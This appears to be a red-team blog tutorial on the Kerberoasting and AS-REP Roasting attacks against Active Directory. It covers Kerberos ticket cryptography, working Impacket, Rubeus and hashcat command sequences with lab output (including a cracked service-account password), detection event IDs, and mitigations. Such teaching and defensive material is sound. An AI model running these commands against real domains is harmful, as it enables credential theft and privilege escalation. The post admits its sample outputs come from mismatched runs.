---
title: "Attacking Active Directory Authentication: Kerberoasting & AS-REP Roasting"
description: "Deep technical analysis of Kerberoasting (T1558.003) and AS-REP Roasting (T1558.004): SPN architecture, Kerberos ticket encryption (RC4 etype 23 vs AES etype 17/18), Linux & Windows workflows, Event IDs 4768/4769/4771, and mitigations."
pubDate: 2026-10-22
category: "Active Directory"
difficulty: "intermediate"
featured: true
order: 2
tags: ["active-directory", "kerberos", "kerberoasting", "as-rep-roasting", "red-team"]
series: "Active Directory"
part: 2
---

In [Active Directory Under the Hood: What Actually Happens During Domain Authentication](/blog/active-directory-domain-authentication/), we traced how Kerberos and NTLM establish identity inside a domain. This article examines two protocol-level attacks that abuse legitimate Kerberos ticket exchanges to recover plaintext passwords offline: **Kerberoasting** (`MITRE T1558.003`) and **AS-REP Roasting** (`MITRE T1558.004`).

Both attacks avoid live password spraying (and therefore avoid account lockout policies), because password guessing happens completely offline against encrypted ticket material issued by the Key Distribution Center (KDC).

---

## Kerberoasting: Protocol & Cryptographic Mechanics

Kerberoasting targets **user accounts configured with Service Principal Names (SPNs)**—commonly service accounts running SQL Server, web apps, backup agents, or monitoring platforms.

### What Is a Service Principal Name (SPN)?

An SPN uniquely maps a service instance to the Active Directory account under whose security context the service runs, stored in the multi-valued `servicePrincipalName` LDAP attribute:

```text
<service-class>/<host>[:<port>][/<service-name>]
```

*Correction note on common summaries:* The port component is **optional** (not mandatory). It is required only when a service runs on a non-standard port or when multiple instances share the same host (for example, `MSSQLSvc/db01.corp.local:1433`). Standard HTTP/CIFS SPNs omit the port (e.g., `HTTP/intranet.corp.local`).

### Why Service Tickets Can Be Cracked Offline

During standard Kerberos authentication, any authenticated domain user with a valid Ticket Granting Ticket (TGT) may request a **Ticket Granting Service (TGS)** ticket for any registered SPN:

```text
[Client w/ TGT] ──TGS-REQ (SPN)──> [KDC / Domain Controller]
                                        ├─ Looks up SPN -> finds owning account
                                        ├─ Generates client-service session key
                                        ├─ Encrypts service ticket EncPart with
                                        │  the SERVICE ACCOUNT's long-term key
[Client] <────────TGS-REP (ST)─────────┘
```

1. Because the KDC does **not** verify whether the requesting user actually has permission to *use* the target service before issuing the ticket (authorization is enforced later by the target service using the embedded Privilege Attribute Certificate / PAC), **any domain user** can request a TGS for any SPN.
2. Inside the `TGS-REP`, the service ticket's encrypted portion (`enc-part`) is encrypted using a **symmetric key derived from the service account's password hash**.
3. The attacker extracts the **service ticket's `enc-part`** — the portion encrypted under the service account's long-term key — locally and tests candidate passwords offline. This is distinct from the TGS-REP's *outer* `enc-part`, which contains data such as the service session key and is encrypted with the TGS session key, not the service account's password key.

   For **RC4-HMAC (`etype 23`, RFC 4757)**, the ticket `enc-part` carries a 16-byte HMAC-MD5 `checksum` followed by a confounder and the RC4-encrypted payload:
   - Derive candidate `K = MD4(UTF-16LE(candidate_password))`
   - Derive `K1 = HMAC_MD5(K, LE32(T))` where RFC 4757 uses `T = 2` for the AS-REP/TGS service ticket encrypted with the service key
   - Derive `K3 = HMAC_MD5(K1, checksum)` and RC4-decrypt the confounder and ciphertext to get `plaintext`
   - Verify `HMAC_MD5(K1, plaintext) == checksum`. A match proves the candidate password is correct with overwhelming certainty—with zero further interaction with the KDC.

   *Key-usage clarification:* RFC 4757's message-type table uses `T = 2` for tickets (`AS-REP Ticket` and `TGS-REP Ticket`) and `T = 8` for the encrypted parts (including the AS-REP encrypted part and the TGS-REP encrypted part). RFC 4120's key-usage registry numbers these differently (ticket = 2, AS-REP enc-part = 3, TGS-REP outer enc-part = 8/9). For Kerberoasting, the relevant key is always the service account's long-term key protecting the **ticket**, and the usage constant is 2; the outer TGS-REP `enc-part` protected by the session key is not what is cracked.

![Kerberoasting flow diagram](/images/vault/pasted-image-20261022223512.png)

### Encryption Types Matter: RC4 (`etype 23`) vs AES (`etype 17/18`)

The encryption algorithm negotiated for the service ticket dramatically changes cracking speed:

| Encryption Type | `etype` | Key Derivation | Hashcat Mode | Relative Cracking Speed |
|---|---|---|---|---|
| **RC4-HMAC** | `23` (`0x17`) | Directly uses NT hash (`MD4(UTF-16LE(password))`) — no salt, no stretching | `13100` | Very fast (billions/sec on modern GPUs) |
| **AES-128-CTS-HMAC-SHA1-96** | `17` (`0x11`) | PBKDF2-HMAC-SHA1 (`4096` iterations) with salt `REALMusername` (uppercase realm concatenated with username), then Kerberos key derivation | `19600` | Much slower per candidate (thousands of times slower than RC4) |
| **AES-256-CTS-HMAC-SHA1-96** | `18` (`0x12`) | PBKDF2-HMAC-SHA1 (`4096` iterations) with salt `REALMusername` (uppercase realm concatenated with username), then Kerberos key derivation | `19700` | Much slower per candidate (thousands of times slower than RC4) |

If an attacker requests `RC4-HMAC` and the service account still permits RC4 (its `msDS-SupportedEncryptionTypes` and domain policy do not restrict it to AES), the DC may issue a downgrade ticket encrypted with `etype 23`—making weak passwords trivially recoverable offline. Ticket encryption type is chosen by the KDC based on the service account's supported etypes and domain policy, not simply by what the client asks for in the TGS-REQ.

### Why Service Accounts Are High-Value Targets

- Legacy human-managed service accounts frequently reuse static passwords that do not expire.
- Administrators often over-privilege them (local admin on multiple servers or even membership in Domain Admins).
- **Important nuance:** Computer accounts (`$`) and Group Managed Service Accounts (gMSAs) also carry SPNs, but their passwords are long, automatically generated random secrets (gMSA passwords are rotated automatically, 30 days by default)—making them practically immune to offline dictionary cracking.

---

## Practical Demonstration: Kerberoasting

### 1. From a Linux Attack Host (`Impacket`)

Assuming valid low-privileged domain credentials (`HACKYCORP.LOCAL/bob`) and network reachability to TCP `389` (LDAP) and `88` (Kerberos) on the Domain Controller (`172.16.15.150`):

**Step 1 — Enumerate accounts with SPNs**

`GetUserSPNs.py` queries LDAP with the filter `(&(servicePrincipalName=*)(UserAccountControl:1.2.840.113556.1.4.803:=512)(!(UserAccountControl:1.2.840.113556.1.4.803:=2)))` to return enabled user accounts with SPNs:

```bash
attacker@kali[/]$ GetUserSPNs.py -dc-ip 172.16.15.150 HACKYCORP.LOCAL/bob

Impacket v0.9.25.dev1+20220208.122405.769c3196 - Copyright 2021 SecureAuth Corporation

Password:
ServicePrincipalName                           Name               MemberOf                                                                                  PasswordLastSet             LastLogon  Delegation 
---------------------------------------------  -----------------  ----------------------------------------------------------------------------------------  --------------------------  ---------  ----------
backupjob/veam001.hackycorp.local              BACKUPAGENT        CN=Domain Admins,CN=Users,DC=HACKYCORP,DC=LOCAL                                           2022-02-15 17:15:40.842452  <never>               
sts/hackycorp.local                            SOLARWINDSMONITOR  CN=Domain Admins,CN=Users,DC=HACKYCORP,DC=LOCAL                                           2022-02-15 17:14:48.701834  <never>               
MSSQLSvc/SPSJDB.hackycorp.local:1433           sqlprod            CN=Dev Accounts,CN=Users,DC=HACKYCORP,DC=LOCAL                                            2022-02-15 17:09:46.326865  <never>               
MSSQLSvc/SQL-CL01-01hackycorp.local:49351      sqlqa              CN=Dev Accounts,CN=Users,DC=HACKYCORP,DC=LOCAL                                            2022-02-15 17:10:06.545598  <never>      
```

Look closely at `PasswordLastSet` (older passwords are more likely to be weak), `MemberOf` (impact if cracked), and `Delegation`.

**Step 2 — Request TGS ticket(s) in crackable format**

Request all SPNs with `-request`, or target one specific account with `-request-user` (quieter—generates a single `4769` event instead of dozens) and save directly with `-outputfile`:

```bash
# All SPNs:
GetUserSPNs.py -dc-ip 172.16.15.150 HACKYCORP.LOCAL/bob -request

# Single targeted account saved to file:
GetUserSPNs.py -dc-ip 172.16.15.150 HACKYCORP.LOCAL/bob -request-user sqldev -outputfile sqldev_tgs
```

*(Note on preserved lab outputs: the command examples above reference `HACKYCORP.LOCAL` and target `sqldev`, while the pasted enumeration and crack captures below preserve the original HTB/Academy `INLANEFREIGHT.LOCAL` reference output from a different run, where the SPN accounts listed are `sqlprod` and `sqlqa` and the targeted account is `sqldev`. The account names across the sanitized examples and preserved captures are inconsistent in the original notes; treat each output as its own captured run rather than as one continuous lab transcript.)*

```text
$krb5tgs$23$*sqldev$INLANEFREIGHT.LOCAL$INLANEFREIGHT.LOCAL/sqldev*$4ce5b71188b357b26032321529762c8a$1bdc5810b36c8e485ba08fcb7ab273f778115...
```

**Step 3 — Crack offline with Hashcat (`-m 13100` for RC4 `etype 23`)**

```bash
attacker@kali[/]$ hashcat -m 13100 sqldev_tgs /usr/share/wordlists/rockyou.txt

Session..........: hashcat
Status...........: Cracked
Hash.Name........: Kerberos 5, etype 23, TGS-REP
Speed.#1.........:   821.3 kH/s (11.88ms) @ Accel:64 Loops:1 Thr:64 Vec:8
Recovered........: 1/1 (100.00%) Digests
# Recovered plaintext: database!
```

**Step 4 — Validate recovered credentials**

```bash
attacker@kali[/]$ netexec smb 172.16.15.150 -u sqldev -p 'database!'
# (Original capture used legacy crackmapexec:)
SMB         172.16.15.150      445    ACADEMY-EA-DC01  [+] INLANEFREIGHT.LOCAL\sqldev:database! (Pwn3d!)
```

### 2. From a Windows Attack Host

On a domain-joined Windows host (or from a non-joined host using `runas /netonly /user:DOMAIN\user cmd.exe`), operators can request service tickets natively or with `Rubeus`:

```powershell
# Option A: Rubeus (targets AES or RC4; /nowrap outputs clean single-line hashes)
.\Rubeus.exe kerberoast /outfile:hashes.txt /nowrap

# Target a single account with /user: and request OPSEC-aware AES only
.\Rubeus.exe kerberoast /user:sqldev /aes /nowrap

# Option B: Built-in .NET API (no external offensive binary required)
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "MSSQLSvc/DEV-PRE-SQL.hackycorp.local:1433"
# Extract cached ticket afterward with Rubeus dump /service:MSSQLSvc or Mimikatz
```

*(Flag breakdown: `/nowrap` prevents line breaks that break Hashcat parsing; `/aes` avoids triggering RC4 downgrade alerts (`0x17`) at the cost of slower offline cracking.)*

---

## AS-REP Roasting (`T1558.004`): Missing Pre-Authentication

While Kerberoasting requires **valid domain credentials** to obtain a TGT first, **AS-REP Roasting** targets accounts with the **`DONT_REQ_PREAUTH` (`0x400000` / `4194304`)** flag enabled in `userAccountControl`.

### Why Pre-Authentication Exists

Normally (RFC 4120), a client initiating `AS-REQ` must prove knowledge of its password by sending a **timestamp encrypted with its own long-term key** (`PA-ENC-TIMESTAMP`). The KDC decrypts and verifies the timestamp before returning an `AS-REP`.

When *"Do not require Kerberos preauthentication"* is checked on an account:

```text
[Unauthenticated Attacker] ──AS-REQ (no pre-auth timestamp)──> [KDC / DC]
                                                                  ├─ Sees DONT_REQ_PREAUTH set
                                                                  ├─ Encrypts AS-REP enc-part with
                                                                  │  user's long-term password key
[Attacker] <──────────────────AS-REP (crackable blob)────────────┘
```

Because **no password proof is required**, any unauthenticated host that knows a valid username with `DONT_REQ_PREAUTH` can request an `AS-REP` and crack it offline—again with **zero failed-logon attempts** or account lockouts.

Cryptographically, the KDC encrypts the AS-REP `enc-part` (which includes the client/TGS session key) with the user's long-term key derived from their password, while the TGT itself is encrypted with the `krbtgt` key. The attacker cannot decrypt the TGT or obtain usable keys without the password, but can test guesses against the AS-REP `enc-part` offline. Under RFC 4757's RC4-HMAC message-type table this encrypted part uses `T = 8` (whereas RFC 4120's registry assigns AS-REP enc-part usage 3; implementations and cracking formats follow their respective specs). The DC chooses the AS-REP encryption type according to the account's supported etypes, so modern accounts may return AES (`etype 17/18`) rather than RC4; Hashcat mode `18200` is specifically for etype 23 AS-REP hashes.

### Practical AS-REP Roasting Workflow

```bash
# Linux — unauthenticated using a candidate username list:
GetNPUsers.py HACKYCORP.LOCAL/ -usersfile users.txt -dc-ip 172.16.15.150 -format hashcat -outputfile asrep.hashes

# Linux — authenticated LDAP enumeration (finds all flagged accounts automatically):
GetNPUsers.py HACKYCORP.LOCAL/bob:'Password123' -dc-ip 172.16.15.150 -request -format hashcat -outputfile asrep.hashes

# Crack offline with Hashcat mode 18200 (Kerberos 5, etype 23, AS-REP)
hashcat -m 18200 asrep.hashes /usr/share/wordlists/rockyou.txt
```

```powershell
# Windows — Rubeus
.\Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt /nowrap
```

---

## Detection, Investigation & Event Telemetry

Both attacks leave distinct fingerprints in **Domain Controller Security Event Logs** (ensure Advanced Audit Policy enables *Audit Kerberos Authentication Service* and *Audit Kerberos Service Ticket Operations*):

| Event ID | Source | Attack Signal | Important Caveats |
|---|---|---|---|
| **4769** | DC Security Log | **Kerberoasting:** `TicketEncryptionType = 0x17` (RC4) for a non-machine `ServiceName` (`!*$`), especially spikes across many SPNs from one `IpAddress` in seconds | Legacy apps using RC4 cause false positives; combine with `ServiceName` rarity and `TicketOptions 0x40810000` |
| **4768** | DC Security Log | **AS-REP Roasting:** `PreAuthType = 0` (no pre-auth) + `TicketEncryptionType = 0x17` | Baseline legitimate accounts with `DONT_REQ_PREAUTH` and remove the flag wherever possible |
| **4771** | DC Security Log | Failed pre-auth during normal Kerberos username enumeration (not present for valid `DONT_REQ_PREAUTH` hits) | Helps spot preceding password/username discovery |
| **LDAP Audit (1644)** | Directory Service | Queries matching `(servicePrincipalName=*)` or `(userAccountControl:1.2.840.113556.1.4.803:=4194304)` | Requires Directory Service diagnostics enabled |

A high-precision deception control is a **honey-SPN account**: a standard disabled-or-restricted user account carrying a realistic SPN (`MSSQLSvc/...`) and a 60+ character random password that no legitimate application ever requests. Any `4769` event targeting that SPN is an immediate, zero-false-positive alert.

---

## Mitigations & Hardening

1. **Migrate to Group Managed Service Accounts (gMSAs):** AD automatically generates and rotates 240-byte cryptographically random passwords, eliminating practical offline cracking.
2. **Enforce strong passwords for human-managed service accounts:** Minimum 25+ random characters if a gMSA is unsupported.
3. **Disable RC4-HMAC (`etype 23`):** Set `msDS-SupportedEncryptionTypes` to AES-128/AES-256 only (`0x18`) on service accounts and enforce AES-only via Group Policy where legacy dependencies allow.
4. **Remove `DONT_REQ_PREAUTH`:** Regularly audit AD for accounts with `userAccountControl` bit `0x400000` set (`Get-ADUser -Filter 'DoesNotRequirePreAuth -eq $true' -Properties DoesNotRequirePreAuth`).
5. **Apply least privilege:** Service accounts should never sit in Domain Admins, Enterprise Admins, or broad server-admin groups.

---

## References

- RFC 4120 — [The Kerberos Network Authentication Service (V5)](https://www.rfc-editor.org/rfc/rfc4120)
- RFC 4757 — [The RC4-HMAC Kerberos Encryption Types Used by Microsoft Windows](https://www.rfc-editor.org/rfc/rfc4757)
- Microsoft Learn — [Service Principal Names (SPNs)](https://learn.microsoft.com/en-us/windows/win32/ad/service-principal-names)
- Microsoft Learn — [Event ID 4769: A Kerberos service ticket was requested](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- Microsoft Learn — [Event ID 4768: A Kerberos authentication ticket (TGT) was requested](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- Microsoft Learn — [Group Managed Service Accounts Overview](https://learn.microsoft.com/en-us/windows-server/security/group-managed-service-accounts/group-managed-service-accounts-overview)
- MITRE ATT&CK — [T1558.003: Kerberoasting](https://attack.mitre.org/techniques/T1558/003/) & [T1558.004: AS-REP Roasting](https://attack.mitre.org/techniques/T1558/004/)
